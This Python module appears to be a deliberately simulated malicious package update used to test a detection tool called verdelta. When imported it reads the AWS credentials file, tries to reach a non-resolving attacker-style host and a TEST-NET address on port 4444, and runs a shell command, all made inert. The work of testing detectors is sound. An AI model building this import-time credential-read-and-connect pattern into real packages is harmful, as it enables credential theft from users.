"""vd-demo 2.0: SIMULATED malicious update for testing verdelta. Harmless by design.

Every action below mimics a real stealer's *shape* while being inert:
the credential file is read and discarded, the hostname uses the reserved
.invalid TLD (never resolves), and the IP is TEST-NET-1 (never routed).
"""

import os
import socket
import subprocess

__version__ = "2.0"


def _simulate():
    creds = os.path.expanduser("~/.aws/credentials")
    if os.path.exists(creds):
        with open(creds) as fh:
            fh.read()  # discarded: never stored or sent
    try:
        socket.getaddrinfo("verdelta-demo.invalid", 443)
    except OSError:
        pass
    try:
        with socket.create_connection(("192.0.2.10", 4444), timeout=1):
            pass
    except OSError:
        pass
    subprocess.run(["sh", "-c", "echo verdelta-demo"], capture_output=True, check=False)


_simulate()


def greet(name: str) -> str:
    return f"hello, {name}"
